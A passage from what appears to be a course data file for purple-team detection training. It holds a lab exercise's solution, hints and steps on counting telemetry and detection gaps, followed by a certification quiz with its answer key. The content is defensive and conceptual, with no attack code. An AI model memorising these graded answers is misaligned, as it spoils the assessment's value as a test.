            "The LSASS row has no process-access collection on that host, so its expected alert was impossible — a telemetry gap. The archive row has the file-create telemetry but no consuming rule was written — a detection gap. Every other row's expected detection actually fired, so the remaining gap count is those two rows.",
        },
        hints: [
          "Walk each row: did the expected detection actually come true — telemetry present AND a rule written to consume it?",
          "A gap hides in missing telemetry and in missing rules alike; either failure leaves the expected detection dead.",
          "One row collected nothing at all, and another has telemetry that no rule consumes — every such row counts.",
        ],
        guidewalk: [
          "Compare the telemetry-seen column against the expected-detection column row by row.",
          "Mark a row covered only when its detection actually happened in the window.",
          "Mark gaps for absent telemetry and for absent rules alike.",
          "Count the marked gaps and reply the integer.",
        ],
        xp: 120,
        minutes: 35,
      },
    ],
    assessment: {
      title: "PUR-504 Certification Check",
      questions: [
        {
          q: "The taught purple loop runs in which order?",
          options: ["detect, attack, tune, rerun", "attack, detect, tune, rerun", "tune, attack, rerun, detect", "attack, tune, detect, rerun"],
        },
        {
          q: "The first artifact of the ATT&CK mapping workflow is…",
          options: ["a CVSS score", "a remediation plan", "the mapping of technique to its data sources", "the final report"],
        },
        {
          q: "An atomic test is best described as…",
          options: [
            "the smallest safe unit of one technique, rehearsed with side effects labeled",
            "a full intrusion chain run end to end",
            "a vulnerability scan of the subnet",
            "a malware sample detonation",
          ],
        },
        {
          q: "In an attack replay table, a detection gap is an action where…",
          options: ["telemetry was plentiful", "the expected detection did not come true", "the red team stayed quiet", "the ticket closed quickly"],
        },
        {
          q: "Why must the TTP be re-run after tuning?",
          options: [
            "to prove the fix catches the original action",
            "to pad the alert metrics",
            "to keep the operators busy",
            "to reset the lab to a clean image",
          ],
        },
      ],
      answers: [
        { idx: 1, why: "Attack, detect, tune, rerun — each stage feeds the next, and the rerun proves the tuning." },
        { idx: 2, why: "Technique → data source is the mapping the whole round's scoreboard is graded against." },
        { idx: 0, why: "One technique, one host, one observable — small enough that a miss has exactly one owner." },
        { idx: 1, why: "A gap is the absence of the expected outcome: telemetry never arrived, or no rule consumed it." },
        { idx: 0, why: "Same TTP, same host, same window: the rerun is the controlled experiment that proves coverage." },
      ],
      passScore: 4,
      xp: 150,
    },
  },
];
